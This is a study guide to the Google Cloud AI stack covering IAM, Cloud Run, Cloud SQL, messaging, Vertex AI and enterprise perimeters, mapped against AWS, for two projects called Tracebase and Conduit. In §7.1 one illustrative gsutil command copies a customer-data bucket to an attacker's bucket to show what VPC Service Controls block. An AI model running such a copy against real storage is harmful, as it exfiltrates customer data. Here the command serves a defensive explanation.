# 12 · GCP AI Stack (with AWS Mapping)

How the GCP pieces under Tracebase and Conduit actually work: identity, compute, data, messaging and Vertex AI. It covers the mechanisms (so you can predict behavior), the trade-offs (so you can defend choices), and the failure modes (so you can debug at 2 a.m.). It's written against your AWS mental model.

GCP changes fast. Every limit, default, product name and price here is **[verify]** before you rely on it. The *mechanisms* are stable.

---

## 1. Resource model and IAM: the part everything else depends on

### 1.1 Resource hierarchy

```
Organization (tied to a Workspace/Cloud Identity domain)
 └─ Folders (optional, nestable: e.g. prod/, dev/)
     └─ Projects (billing + API enablement + quota + IAM boundary)
         └─ Resources (Cloud Run service, bucket, secret, Cloud SQL instance...)
```

- A **project** is roughly an AWS account in role (the isolation, billing and quota boundary), but it's much lighter weight: creating one per environment (`tracebase-dev`, `tracebase-prod`) is normal.
- A project has an id (string, immutable), a number (used in service-agent emails), and a name.
- **APIs must be enabled per project** (`gcloud services enable run.googleapis.com aiplatform.googleapis.com ...`). "API not enabled" (`SERVICE_DISABLED`) is the most common first-deploy error.
- With a personal Gmail account you have no organization, just standalone projects. Org-level controls (org policies, VPC-SC) then aren't available; mention that limitation honestly.

### 1.2 How IAM evaluates a request

```
principal  +  permission (e.g. run.services.update)  +  resource
   → collect ALLOW policies on resource and every ancestor (project, folders, org) — the UNION
   → check DENY policies (evaluated first; deny wins)                      [verify deny-policy scope]
   → evaluate IAM Conditions (CEL expressions: time, resource name, tags) on matching bindings
   → allowed iff some allow binding grants a role containing the permission and no deny matches
```

Key consequences:
- **Inheritance is additive.** You can't "remove" an inherited grant with an allow policy at a lower level. A project Editor granted at the folder level is Editor on every project in it. Use deny policies or restructure the hierarchy.
- **Roles are bundles of permissions:**
  - *Basic* (Owner/Editor/Viewer): enormous, avoid.
  - *Predefined* (`roles/run.invoker`, `roles/aiplatform.user`): use these.
  - *Custom*: you maintain them.
- **Principals:** `user:`, `group:`, `serviceAccount:`, `domain:`, and federated identities via `principal://` / `principalSet://` (Workload Identity Federation).
- **Org policies are different from IAM.** They constrain *what can be configured*, not *who can do it*. Examples: `iam.disableServiceAccountKeyCreation`, domain-restricted sharing, allowed regions. A deploy can fail with an org-policy violation even when you have every IAM role.
- **Propagation delay:** IAM changes usually apply within seconds to a few minutes, occasionally longer **[verify]**. Right after granting a role, a retry loop in CI is normal; a 10-minute failure is not.

### 1.3 Service accounts vs service agents

| | Service account (yours) | Service agent (Google's) |
| --- | --- | --- |
| Who uses it | Your workload's identity (Cloud Run runtime, CI) | A Google service acting on your project (e.g. Cloud Run pulling your image, Pub/Sub minting push tokens) |
| Email | `name@PROJECT_ID.iam.gserviceaccount.com` | `service-PROJECT_NUMBER@<service>.iam.gserviceaccount.com` |
| Managed by | You | Google (auto-created, granted a service-agent role) |
| Typical failure | Missing a role your code needs | Removed or missing role, so the platform can't do its job (e.g. can't pull from Artifact Registry in another project, can't use a CMEK key) |

**Default compute service account trap:** Cloud Run (and Compute Engine) uses the project's default compute SA unless you specify one. Historically it was auto-granted **Editor** on the project, which is massively over-privileged. Always deploy with `--service-account=sa-tracebase-api@...`, one SA per service. Orgs can disable the automatic grant via org policy **[verify]**.

### 1.4 Impersonation and `actAs` (the privilege-escalation surface)

- **Impersonation:** a principal with `roles/iam.serviceAccountTokenCreator` on SA X can mint access tokens *as X* (`iamcredentials.generateAccessToken`). That's how you test "does the SA have the right permissions?" locally: `gcloud ... --impersonate-service-account=X`. It's better than downloading keys.
- **`iam.serviceAccounts.actAs`** (in `roles/iam.serviceAccountUser`): needed to *deploy a resource that runs as* SA X. Without it, a deploy fails with a permission error about `actAs`.
- **Why it's sensitive:** anyone who can deploy code that runs as X effectively *is* X. Granting `serviceAccountUser` at the project level lets the CI identity act as *every* SA in the project, including powerful ones. **Grant it on the specific SA resource only.**

### 1.5 Application Default Credentials (ADC): how libraries find credentials

Google client libraries search in this order:

```
1. GOOGLE_APPLICATION_CREDENTIALS env var → a credential file (SA key JSON or external-account config)
2. User ADC file from `gcloud auth application-default login`
   (~/.config/gcloud/application_default_credentials.json)
3. Metadata server (on Cloud Run / GCE / GKE): http://metadata.google.internal
   → returns short-lived (≈1h) OAuth access tokens for the ATTACHED service account
```

- Note: `gcloud auth login` (the CLI's own credentials) and `gcloud auth application-default login` (ADC for libraries) are **different credential stores**. "gcloud works but my Python code gets 403" is very often this.
- **Classic ADC bug:** locally your code runs as **you** (Owner, so everything works); in Cloud Run it runs as the SA (missing a role, so 403). Fix: test locally with impersonation (`gcloud auth application-default login --impersonate-service-account=...`) so dev uses the same permissions as prod.
- **Quota project:** with user credentials, some APIs bill/quota against a "quota project." Mismatches produce confusing `USER_PROJECT_DENIED` or quota errors. `gcloud auth application-default set-quota-project` fixes it.

### 1.6 Workload Identity Federation (WIF) for GitHub Actions: the token exchange

No JSON keys in GitHub secrets. Here's the flow:

```
1. GitHub Actions job requests an OIDC ID token from GitHub
   (iss=https://token.actions.githubusercontent.com, sub="repo:OWNER/REPO:ref:refs/heads/main",
    claims: repository, repository_owner, ref, workflow, actor, ...)
2. The job sends it to Google STS (sts.googleapis.com/v1/token) as a token exchange:
   "this external token, for audience = my Workload Identity Pool Provider"
3. STS validates signature/issuer, applies the provider's ATTRIBUTE MAPPING
   (google.subject = assertion.sub, attribute.repository = assertion.repository)
   and ATTRIBUTE CONDITION (e.g. assertion.repository == "SamanPandey-in/tracebase")
4. STS returns a short-lived FEDERATED token for principal://.../subject/<sub>
5a. Direct resource access: grant roles to principalSet://.../attribute.repository/OWNER/REPO, or
5b. Impersonation: the federated principal has roles/iam.workloadIdentityUser on a deploy SA →
    iamcredentials.generateAccessToken → SA access token used by gcloud/terraform
```

(`google-github-actions/auth` does steps 1–5.)

**Security-critical detail:** the **attribute condition** is what stops *any* GitHub repository from authenticating as your provider. Without a condition restricting `repository` (or `repository_owner`), the trust is far too broad. Google has tightened requirements for GitHub providers, but **set an explicit condition anyway** **[verify current enforcement]**. Restrict to branch or environment for prod deploys.

**AWS analogue:** GitHub OIDC → `sts:AssumeRoleWithWebIdentity` with a trust-policy condition on `token.actions.githubusercontent.com:sub`. It's the same idea; GCP inserts an STS federation step plus an (optional) SA impersonation hop.

---

## 2. Cloud Run internals

### 2.1 Execution model vs Lambda and Fargate

| | Lambda | ECS Fargate (Dreamer) | Cloud Run service |
| --- | --- | --- | --- |
| Unit | Execution environment | Task (always on while desired count > 0) | **Container instance** |
| Requests per unit | **1 at a time** | Unlimited (your server) | **Up to `concurrency`** (default 80, max 1000 **[verify]**) |
| Scale to zero | Yes | No (desired count) | Yes (or min instances) |
| Scaling signal | Invocations | Your autoscaling policy | Concurrent requests per instance vs target utilization + CPU **[verify details]** |
| Max request duration | 15 min | n/a | **60 min** (services) **[verify]** |
| Packaging | Zip / container | Container | Container (any language, listens on `$PORT`) |
| Background work | Frozen after the response | Fine | **Depends on CPU allocation mode (§2.2)** |

**Concurrency is the key difference from Lambda.** One Cloud Run instance serves many requests at once, so connection pools, in-memory caches and an async event loop are shared, and you get far fewer instances (and DB connections) than Lambda would need for the same load. The flip side: one CPU-heavy or blocking request slows every other request on that instance. For FastAPI on asyncio, concurrency 20–80 is natural. For CPU-bound handlers (PDF parsing), set concurrency low (1–4) or move the work to jobs.

### 2.2 CPU allocation: the source of most "my background task never finished" bugs

- **Request-based billing ("CPU only allocated during request processing"):** outside of active requests, the instance's CPU is **throttled to near zero**. Anything you `asyncio.create_task()` and leave running after returning the response (span flushes, log batches, follow-up LLM calls) **stalls** until the next request arrives, and may never finish before the instance is shut down. You pay only for request time.
- **Instance-based billing ("CPU always allocated"):** CPU is available for the instance's whole lifetime. Background threads, pollers and long-running workers behave normally. You pay for the instance's lifetime, but at a lower per-second rate **[verify]**.

**Tracebase implication:** the worker (a polling loop over the Postgres job table) **must** be instance-based with min instances ≥ 1, *or* be restructured as push-driven (Cloud Tasks/Pub/Sub POSTs a request per job), *or* run as a **worker pool** (Cloud Run's resource type for non-HTTP, pull-based workloads) **[verify GA status]**. That's the core of spike Tracebase P1-04.

### 2.3 Instance lifecycle

```
cold start:  schedule instance → pull image (cached per region; image size matters)
             → start container → STARTUP PROBE passes (default: TCP on $PORT) → receives traffic
serve:       requests up to `concurrency`; LIVENESS probe (optional HTTP/gRPC) can restart a stuck instance
idle:        kept warm for a while (no guarantee; Google may keep idle instances up to ~15 min) [verify]
shutdown:    SIGTERM → ~10 s grace → SIGKILL                                              [verify]
```

- **Startup CPU boost** gives extra CPU during startup; it helps Python apps with heavy imports.
- **Min instances** keep N instances warm (billed even when idle). Use it for the interview-demo URL.
- **Max instances** is your **safety valve for downstream systems**: it caps DB connections and model-API concurrency (§3.4).
- **SIGTERM handling** matters for workers: catch it, stop claiming new jobs, checkpoint the current step, release the lease, exit. That's the same as ECS task draining.
- **Execution environments:** gen1 (gVisor sandbox, faster cold starts, some syscall incompatibilities) vs gen2 (microVM, full Linux compatibility, better CPU/network performance, needed for some features like network file systems) **[verify current defaults]**.

### 2.4 Networking and auth

- **Ingress:** `all` / `internal` / `internal-and-cloud-load-balancing`. The Tracebase worker and Conduit's internal admin APIs shouldn't be `all`.
- **Invoker auth:** require authentication, and callers need `roles/run.invoker` plus a **Google-signed ID token** whose audience is the service URL. Service-to-service calls fetch the ID token from the metadata server. Pub/Sub and Cloud Tasks mint these tokens for you (§4).
- **Egress to a VPC** (needed for Cloud SQL private IP or Memorystore): **Direct VPC egress** (the newer, simpler option) or a Serverless VPC Access connector (an extra managed resource) **[verify]**. Forget this and private-IP connections simply **time out**: no auth error, just silence.
- **Cloud Run jobs:** run-to-completion containers with N tasks, configurable parallelism, per-task retries and a task timeout (hours) **[verify max]**. `CLOUD_RUN_TASK_INDEX` and `CLOUD_RUN_TASK_COUNT` env vars let you shard work. That's Conduit's batch ingestion: shard documents by `index % count`.
- **GPUs on Cloud Run:** NVIDIA L4 (and newer types **[verify]**), with instance-based CPU required and minimum CPU/memory sizes. Scale to zero is supported, but cold start includes model loading. See [AI-11 §13].

---

## 3. Cloud SQL for PostgreSQL: connectivity, auth and pooling

### 3.1 Connectivity options

| Option | How it works | Use |
| --- | --- | --- |
| Public IP + authorized networks | Classic IP allowlist | Avoid (Cloud Run has no fixed egress IP without extra setup) |
| **Public IP + Cloud SQL Auth Proxy / language connectors** | The client gets an **ephemeral client certificate** from the Cloud SQL Admin API (authorized by IAM `roles/cloudsql.client`) and opens an mTLS tunnel. No IP allowlist needed | Simplest secure default; Cloud Run's built-in integration mounts a unix socket `/cloudsql/PROJECT:REGION:INSTANCE` |
| **Private IP via Private Service Access (PSA)** | Your VPC is peered with a Google-managed producer VPC where the instance lives; needs Cloud Run VPC egress | No public endpoint; standard enterprise answer |
| Private Service Connect (PSC) | A consumer endpoint in your VPC; no peering | Cross-project/org patterns **[verify]** |

**Python:** the `cloud-sql-python-connector` package supports asyncpg. It handles cert refresh and IAM auth. Connector vs proxy is mostly about whether you want a sidecar process or an in-process library.

### 3.2 IAM database authentication

- Create a DB user mapped to a service account (`sa-tracebase-api@PROJECT.iam`). At connect time, the **password is a short-lived OAuth access token**; the connector fetches and refreshes it.
- **Wins:** no DB password in Secret Manager to rotate, access is revoked by removing IAM, and connections are attributable per service.
- **Gotcha:** the IAM user still needs **Postgres-level GRANTs** (schema/table privileges). IAM only gets you a login. "Login works but `permission denied for table runs`" means you're missing the SQL grant, not the IAM role.

### 3.3 pgvector on Cloud SQL

Supported as an extension (`CREATE EXTENSION vector`). The version depends on the instance's Postgres version and maintenance updates. Check that it's ≥ the version with HNSW and iterative index scans (0.8) before relying on [AI-04 §4] features **[verify]**. Index builds are memory-hungry: raise `maintenance_work_mem` for the session, build after bulk load, and watch out for small shared-core tiers. **AlloyDB** adds a ScaNN index and a columnar engine: that's the scale-up path, at a higher cost.

### 3.4 Connection math: the #1 production failure in this architecture

```
max DB connections needed ≈ Σ over services ( max_instances × pool_size_per_instance )
must be < max_connections (depends on instance tier; small tiers allow only tens) − reserved/admin slots
```

**Failure story:** Tracebase eval runs fan out → Cloud Run scales the worker to 50 instances × a pool of 10 = 500 connections → Postgres rejects new ones (`FATAL: remaining connection slots are reserved...` / `too many clients`). The eval *and* the API fail together.

Fixes, in order:
1. Set `--max-instances` on every service that touches the DB.
2. Small pools (2–5) per instance. With async drivers and high Cloud Run concurrency, a few connections serve many requests.
3. Keep transactions short. Never hold a connection across an LLM call (that's seconds of idle connection per request!). Acquire → write → release.
4. A connection pooler (PgBouncer in transaction mode, or Cloud SQL's managed connection pooling **[verify availability/tier]**). With transaction pooling, beware session features: `LISTEN/NOTIFY` (used by your SSE design!), session-level `SET`, and some prepared statements. Run the `LISTEN` connection directly, outside the pooler.
5. A bigger tier (more memory → higher `max_connections`).

**AWS analogue:** Lambda + RDS connection exhaustion → RDS Proxy. Same physics.

---

## 4. Messaging: Pub/Sub vs Cloud Tasks (semantics, not just names)

### 4.1 Pub/Sub

- **Model:** topics → subscriptions (each subscription gets every message; fan-out). Pull or **push** (Pub/Sub POSTs to your HTTPS endpoint).
- **Delivery: at-least-once.** A message is redelivered if it isn't acked before the **ack deadline** (default 10 s, max 600 s; client libraries auto-extend leases for pull) **[verify]**. For push, a 2xx response = ack; non-2xx or timeout = retry with backoff.
- **Ordering keys:** messages with the same key are delivered in order (per region), at the cost of parallelism for that key. A failed message blocks its key until it's acked or dead-lettered.
- **Exactly-once delivery** (pull subscriptions, regional): guarantees no redelivery after a *successful* ack. It doesn't make your side effects idempotent **[verify constraints]**.
- **Dead-letter topic** after N delivery attempts (configurable range, e.g. 5–100 **[verify]**). The Pub/Sub service agent needs publish rights on the DLQ topic and subscribe rights on the source; missing grants silently disable dead-lettering.
- **Push auth:** Pub/Sub attaches an OIDC ID token signed for a chosen service account, with a configurable audience. Your Cloud Run service requires auth, and the push SA gets `run.invoker`.
- **No per-subscription rate limit** in the sense Cloud Tasks has. Push delivery adapts to your endpoint's success rate (slow start/backoff), but you can't say "max 5/s to the model API."

### 4.2 Cloud Tasks

- **Model:** queues of explicit tasks, each targeting one HTTP endpoint (or App Engine). It's not fan-out: each task is dispatched once (at-least-once; rare duplicates).
- **Queue-level rate control:** `max_dispatches_per_second`, `max_concurrent_dispatches`, plus a retry policy (max attempts, min/max backoff, max doublings, max retry duration). **This is exactly what you want in front of a rate-limited model API.**
- **Scheduling:** `schedule_time` gives delayed execution (retry later, reminders, approval expiry checks).
- **Dedup by task name:** creating a task with an existing (or recently deleted) name fails, which gives cheap enqueue idempotency. Named tasks have higher latency/throughput costs **[verify]**.
- **Dispatch deadline:** how long Cloud Tasks waits for your handler's response (default ~10 min, configurable up to ~30 min for HTTP targets **[verify]**). Long agent runs therefore must be **chunked into steps** (checkpoint, enqueue the next step), which you're already doing for durability.

### 4.3 Choosing for Tracebase and Conduit

| Need | Pick | Why |
| --- | --- | --- |
| "Run this agent job, but at most N concurrent model calls" | **Cloud Tasks** | Queue rate/concurrency caps, retries, delays |
| "Run ended → notify metrics, webhooks, Conduit" | **Pub/Sub** | Fan-out to multiple subscribers |
| Transactional enqueue with the run row (no dual write) | **Postgres job table** | Same transaction; the outbox pattern without an outbox |
| Batch ingestion of 10k docs | **Cloud Run jobs** | Sharded run-to-completion |

The dual-write problem (insert run row, then enqueue to Cloud Tasks; the process dies in between, leaving the run stuck in QUEUED forever) is why the plan defaults to a Postgres queue, or to a **transactional outbox** if you use Cloud Tasks: write an `outbox` row in the same transaction, and a relay enqueues it and marks it sent. Interviewers love this.

**AWS mapping:** Pub/Sub ≈ SNS+SQS fan-out (or EventBridge). Cloud Tasks has no exact analogue: SQS + a Lambda with reserved concurrency approximates the rate control; Step Functions for orchestration. BullMQ ≈ Cloud Tasks semantics (rate limiter, delays, retries) on top of Redis.

---

## 5. Secret Manager

- **Secret → versions** (immutable payloads). Aliases and the special `latest` alias. Disable/destroy individual versions.
- **Cloud Run integration:**
  - *Environment variable:* resolved **at instance start**. Pinning `latest` means rotated secrets reach only *new* instances, so old instances keep the old value until recycled.
  - *Mounted volume:* the file reflects the version at read time (`latest` is re-fetched) **[verify]**. Better for rotation, but your code must re-read the file.
- **Rotation:** rotation *schedules* only publish a Pub/Sub notification. **You** implement the rotation (create a new credential, add a version, revoke the old one after a grace period). Rotation without a dual-validity window causes outages.
- **Access:** `roles/secretmanager.secretAccessor` **per secret** (not project-wide) for each service SA.
- **Prefer no secret at all:** IAM DB auth, WIF and attached SAs remove most secrets. What remains is third-party API keys (e.g. a second LLM provider) and Conduit's JWT signing key. For the signing key, consider **Cloud KMS asymmetric keys**: the private key never leaves KMS, Conduit calls `asymmetricSign`, and the public key is served in JWKS.

---

## 6. Vertex AI internals that affect your design

### 6.1 Endpoints and locations

- **Regional endpoints** (`us-central1-aiplatform.googleapis.com`): requests are processed in that region (data residency).
- **Global endpoint** (`location="global"`): Google routes to available capacity, improving availability and reducing 429s, but processing location isn't pinned. Some features aren't available globally **[verify]**.
- **Trade-off:** availability vs residency guarantees. Enterprise customers (FDE!) often require regional. Make the location a per-tenant config in Tracebase.
- Model availability differs per region; new models often launch in a few regions first.

### 6.2 Quotas and capacity: why you get 429s

- Newer Gemini models on Vertex largely use **Dynamic Shared Quota (DSQ)**: no fixed per-project TPM to request. Capacity is shared across customers, and under contention you get `429 RESOURCE_EXHAUSTED` even at modest volume **[verify for your model]**.
- **Provisioned Throughput:** you buy dedicated capacity in throughput units for a term. You get predictable latency and no contention 429s up to your purchase, while overflow can spill to on-demand **[verify]**. It's the enterprise answer for production SLOs.
- **Batch prediction:** submit JSONL from GCS or BigQuery, results land back there asynchronously (completion target within ~24 h), at a significant discount vs online **[verify]**. Use it for Tracebase's nightly full eval suite and Conduit's contextual-enrichment ingest pass.

**Failure story:** Tracebase P4 fires 40 cases × 2 versions × 3 trials × ~6 calls = ~1,400 model calls in a burst → a wave of 429s → naive immediate retries make it worse (retry storm) → the eval run takes longer than the full suite would have at a sane rate, and it's flaky. Fixes:
- client-side concurrency cap (semaphore) + exponential backoff with **full jitter**,
- route eval jobs through a Cloud Tasks queue with `max_concurrent_dispatches`,
- treat 429s as a separate metric (not a failure of the agent),
- batch prediction for nightly runs,
- the global endpoint for dev.

### 6.3 Context caching

- **Implicit caching:** automatic on recent Gemini models. Repeated prefixes get a discount when the cache hits, and `cached_content_token_count` in the usage metadata tells you whether it hit **[verify models/discount]**. Not guaranteed, so treat it as an optimization rather than a contract.
- **Explicit caching:** create a cached-content object (e.g. a 50k-token runbook corpus or a long tool schema) with a TTL, reference it in requests, and pay storage per token-hour plus discounted reads. There's a minimum token count to be cacheable **[verify]**. Worth it when the same big prefix is used many times within the TTL.
- **Same mechanism as [AI-11 §5.7]**, just hosted: prefix match, so stable content goes first.

### 6.4 Data governance answers (asked in every enterprise discovery)

- Google states it doesn't train foundation models on Vertex customer data without permission **[verify current terms]**.
- Abuse-monitoring logging and in-memory caching behaviors exist, with documented ways to opt out for eligible customers **[verify]**.
- **CMEK** for supported Vertex resources (e.g. tuned models, datasets, some caches) **[verify coverage]**.
- **VPC-SC** perimeter support for Vertex AI APIs (§7.2).

### 6.5 Agent stack

- **ADK (Agent Development Kit):** Python-first framework with `Agent`/`LlmAgent` (model + instruction + tools + `sub_agents`), workflow agents (sequential/parallel/loop), tools (functions, OpenAPI, **MCP toolsets**, agent-as-tool), a `Runner` with a `SessionService` (state + events), and **callbacks** before/after model and tool calls (your Tracebase span hooks). Tooling includes `adk web` (dev UI) and `adk eval` **[verify API names]**.
- **Vertex AI Agent Engine:** a managed runtime for deploying agents (ADK, LangGraph, others) with managed sessions and memory **[verify features]**. Trade-off vs Cloud Run: less infra to own vs less control over the runtime, observability and cost. Tracebase exists precisely because teams want *their own* tracing and gating across frameworks.
- **Model Armor:** a screening service for prompts and responses. It detects prompt injection and jailbreaks, harmful content, sensitive data (via Sensitive Data Protection) and malicious URLs, using configurable templates, and can be called as an API from your gateway **[verify]**. In Conduit P8 it's a candidate **detection layer**: defense in depth, never the only control [AI-07 §6].

---

## 7. Enterprise perimeter: VPC-SC and CMEK

### 7.1 Why IAM isn't enough

IAM answers *who* can call an API. It doesn't stop a legitimate identity (or a stolen token) from copying data *out*: for example, `gsutil cp gs://customer-data gs://attacker-bucket-in-another-project` with valid credentials.

### 7.2 VPC Service Controls

- A **service perimeter** around projects plus a set of Google APIs (Storage, BigQuery, Vertex AI, Secret Manager...). Calls that cross the perimeter (resources inside ↔ outside, or requests from outside networks/identities) are blocked even with valid IAM.
- **Ingress/egress rules** allow specific cross-perimeter flows. **Dry-run mode** logs would-be violations before enforcement.
- **Failure signature:** `Request is prohibited by organization's policy. vpcServiceControlsUniqueIdentifier: ...`. Look up that id in audit logs to find which perimeter and rule blocked it.
- It needs an **organization**, so it's not available on personal projects. In interviews, describe it as "the next step for a regulated customer."

### 7.3 CMEK

- Data is encrypted with a key in **Cloud KMS** that you control (rotation, disable, destroy), instead of Google-managed keys.
- The *service agent* of each service needs `cloudkms.cryptoKeyEncrypterDecrypter` on your key. A missing grant makes resource creation fail.
- **Disabling the key makes data inaccessible** (a crypto-shredding capability that customers want), and it's also an outage risk if done accidentally.
- Trade-offs: key-management overhead, per-operation KMS costs, regional key-location constraints (the key must match the resource location).

---

## 8. Observability and cost mechanics

- **Cloud Logging:** stdout/stderr JSON lines become **structured logs** automatically (`severity`, `message`, `logging.googleapis.com/trace` fields link logs to traces). Ingestion beyond a free allotment is billed per GiB **[verify]**. **Logging full prompts and responses gets expensive fast and is a PII risk.** Keep payloads in your span store with retention, log only IDs and metrics, and use exclusion filters or sinks (to GCS/BigQuery) for bulk data.
- **Cloud Trace:** OpenTelemetry-native. Cloud Run propagates the `traceparent` / `X-Cloud-Trace-Context` headers. Billed per span ingested beyond a free tier **[verify]**. Tracebase's own spans complement it rather than replace it.
- **Cloud Monitoring:** built-in Cloud Run metrics (request latencies, instance count, container CPU/memory, billable instance time) plus log-based metrics and alerting policies.
- **Error Reporting** groups stack traces from the logs automatically.

### Budgets: what they do and don't do

- Budgets evaluate **billing data, which lags by hours**. Alerts at thresholds go to email or **Pub/Sub**.
- **Budgets don't cap spend.** A runaway loop at 2 a.m. can burn far past your threshold before the alert lands.
- **Hard stops:** (a) a Pub/Sub budget notification → a function that **disables billing on the project**, which stops *everything* and can delete-protect-break resources (drastic; use it on dev projects only), or (b) **API quota caps** (e.g. lower the Vertex AI request quota on the dev project), which are real-time limits, the better guardrail.
- Your app-level budgets ([AI-08 §7]: per run, per day) are the first line of defense; GCP budgets are the last.

---

## 9. Reference deployment (both projects)

```
GitHub Actions ──(WIF: OIDC → STS → impersonate sa-deployer)──► Artifact Registry ──► Cloud Run deploy
                                                                                │
   ┌────────────────────────────────────────────────────────────────────────────┘
   ▼
tracebase-api      (Cloud Run, request-based CPU, concurrency 40, max-inst 10, SA sa-tb-api)
tracebase-worker   (Cloud Run, instance-based CPU, min 1 / max 5, or worker pool; SA sa-tb-worker:
                    aiplatform.user, cloudsql.client, secretAccessor on 1 secret)
tracebase-ui       (Cloud Run or static hosting)
conduit-gateway    (Cloud Run, MCP Streamable HTTP, SA sa-cd-gw: cloudsql.client, KMS signer)
conduit-ingest     (Cloud Run JOB, sharded tasks, SA sa-cd-ingest: storage.objectViewer, aiplatform.user)
Cloud SQL Postgres (pgvector; IAM DB auth; connector/private IP)    Memorystore/Redis (rate limits) [optional]
Cloud Tasks queue: tb-agent-steps (max_concurrent_dispatches ≈ model concurrency budget)
Pub/Sub: run-events (fan-out)        Cloud Scheduler → metrics rollup job
Secret Manager (3rd-party keys only)  Cloud KMS (Conduit JWT signing)  Budgets + quota caps
```

Each line is a decision you can defend with §1–§8.

---

## 10. AWS → GCP mapping, with semantic differences

| Concern | AWS | GCP | Difference that bites |
| --- | --- | --- | --- |
| Isolation boundary | Account | Project | Projects are cheap and nestable under folders; IAM inherits down the hierarchy |
| Workload identity | IAM role (assumed) | Service account (attached) | SA is an identity *and* a resource; `actAs` controls who can attach it |
| Policy model | Identity + resource policies, explicit deny, SCPs | Allow policies inherited (union) + deny policies + org policies (constraints) | No resource-policy-style "only this principal" without conditions; org policies ≠ SCPs exactly |
| Local creds | Profiles/SSO | ADC (separate from the gcloud CLI login) | The two credential stores confuse everyone once |
| CI federation | OIDC → AssumeRoleWithWebIdentity | OIDC → STS → (impersonate SA) | Attribute condition is mandatory hygiene |
| Serverless compute | Lambda (1 req/env), Fargate | Cloud Run (N req/instance; CPU modes) | Background work after response is throttled in request-based mode |
| Batch | AWS Batch / Fargate tasks | Cloud Run jobs | Built-in task index sharding |
| Registry | ECR | Artifact Registry | Cross-project pulls need the service agent granted |
| Postgres | RDS / Aurora | Cloud SQL / AlloyDB | Connector + IAM DB auth (token as password) is first-class |
| Connection pooling | RDS Proxy | PgBouncer / managed pooling **[verify]** | Same exhaustion physics |
| Queue | SQS | Cloud Tasks (targeted, rate-limited) / Pub/Sub (fan-out) | Cloud Tasks pushes to HTTP; SQS is pull |
| Pub/sub | SNS (+SQS) / EventBridge | Pub/Sub | Push subscriptions with OIDC auth built in |
| Secrets | Secrets Manager | Secret Manager | Rotation is notify-only; env-var secrets resolve at instance start |
| Keys | KMS | Cloud KMS | Service agents need key grants for CMEK |
| Exfil perimeter | (VPC endpoints + policies, SCPs) | VPC Service Controls | VPC-SC is API-level and org-wide |
| Logs/traces | CloudWatch / X-Ray | Cloud Logging / Trace (OTel-native) | Structured JSON on stdout is parsed automatically |
| LLM API | Bedrock | Vertex AI (Gemini, Model Garden) | DSQ vs Bedrock on-demand quotas; global endpoint option |
| Agent runtime | Bedrock AgentCore | Vertex AI Agent Engine | Both are young; check feature parity **[verify]** |
| Guardrails | Bedrock Guardrails | Model Armor | API-callable screening in both |
| Fine-tuning | Bedrock customization / SageMaker | Vertex AI tuning / custom training | Supported model lists differ **[verify]** |
| IaC | CDK / CloudFormation | Terraform (dominant), Pulumi; Config Connector on GKE | No first-party CDK; your CDK skills map onto Terraform/Pulumi concepts |
| Budgets | AWS Budgets (+ Budget Actions) | Budgets + Pub/Sub automation | Neither caps spend natively in real time; use quotas |

---

## 11. Debugging playbook (real failure modes, in the order you'll hit them)

| Symptom | Likely cause | How to confirm | Fix |
| --- | --- | --- | --- |
| `SERVICE_DISABLED` / "API has not been used in project" | API not enabled | The error names the API | `gcloud services enable ...` (in IaC) |
| `PERMISSION_DENIED` in prod, works locally | Local ADC = you (Owner); prod = SA | Log `google.auth.default()` identity at startup; the error names the permission + principal | Grant the minimal role to the SA; test locally via impersonation |
| `PERMISSION_DENIED ... iam.serviceAccounts.actAs` on deploy | CI identity can't attach the runtime SA | Deploy logs | `roles/iam.serviceAccountUser` on *that SA* for the deployer |
| `iam.serviceAccounts.getAccessToken` denied in GitHub Actions | WIF principal lacks `workloadIdentityUser`, or the attribute mapping/condition doesn't match | Compare token claims to the provider condition | Fix the condition/binding to `principalSet://.../attribute.repository/OWNER/REPO` |
| Still denied after granting | IAM propagation, wrong project, condition false, deny policy, VPC-SC | **Policy Troubleshooter** (principal + permission + resource → which binding/deny applies); Policy Analyzer for "who has access" | Adjust; wait/retry briefly |
| Cloud SQL connection **timeouts** | Private IP without VPC egress, or wrong region/instance name | Cloud Run networking config | Direct VPC egress / connector; or use the Auth Proxy path |
| `too many clients` / reserved slots | Connection math (§3.4) | Cloud SQL connection metrics vs instance count | max-instances, smaller pools, pooler, release connections around LLM calls |
| Worker jobs stall until a request arrives | Request-based CPU throttling | Logs show work resuming on new requests | Instance-based CPU / worker pool / push model |
| Jobs lost on deploy | No SIGTERM handling | Gaps around revision rollouts | Handle SIGTERM: stop claiming, checkpoint, release lease |
| Bursty `429 RESOURCE_EXHAUSTED` from Vertex | DSQ contention / quota | 429 rate vs your concurrency | Backoff + jitter, concurrency caps, Cloud Tasks rate, global endpoint, batch, provisioned throughput |
| Rotated secret not picked up | Env-var secret resolved at instance start | Instance age vs rotation time | Volume mount + re-read, or force a new revision |
| Pub/Sub redelivering the same message | Handler slower than the ack deadline, or non-2xx | Delivery-attempt counts | Ack faster (enqueue work), extend the deadline, idempotent handlers, DLQ |
| DLQ never receives messages | Pub/Sub service agent lacks publisher/subscriber grants | Subscription DLQ config warnings | Grant the service agent roles |
| "Prohibited by organization's policy" | VPC-SC or an org-policy constraint | `vpcServiceControlsUniqueIdentifier` in the error → audit logs | Ingress/egress rule or a policy exception |
| The bill spiked overnight | Looping agent, logging payloads, min-instances on GPU, forgotten Cloud SQL tier | Billing reports by SKU; Cloud Run billable instance time | App budgets, quota caps, log exclusions, cleanup scripts |

---

## You must be able to explain

1. How IAM evaluates a request (inheritance, deny, conditions, org policies), and why `actAs` is a privilege-escalation surface.
2. The ADC resolution order, and the "works locally, 403 in prod" bug.
3. The WIF token exchange step by step, and why the attribute condition is critical.
4. Cloud Run concurrency vs Lambda, and what request-based CPU does to background work.
5. The Cloud SQL connector + IAM DB auth flow, and the connection-exhaustion math with its fixes.
6. Pub/Sub vs Cloud Tasks semantics, the dual-write problem, and the transactional outbox.
7. DSQ vs Provisioned Throughput, and how you'd run a 1,400-call eval suite without a 429 storm.
8. What VPC-SC protects against that IAM can't, and what CMEK gives a customer.
9. Why budgets aren't a spend cap, and what you'd use instead.

## Build task (half day) = Phase 0 deploy, done properly

Terraform (or scripted gcloud) for a dev project:
- APIs enabled; one SA per service with minimal roles;
- WIF for GitHub with an attribute condition;
- Cloud Run API (request-based CPU) + worker (instance-based, SIGTERM handler);
- Cloud SQL with the connector and IAM DB auth; one Cloud Tasks queue with a concurrency cap;
- a budget alert + a Vertex quota cap on dev.

Then reproduce three failures on purpose and record the error messages in `notes/gcp-failures.md`: (1) remove a role → read the 403 and run Policy Troubleshooter; (2) set worker max-instances high with a pool of 20 against a small Cloud SQL tier and load it; (3) start a background task after a response in request-based mode and watch it stall. Write the AWS equivalent of each fix next to it.
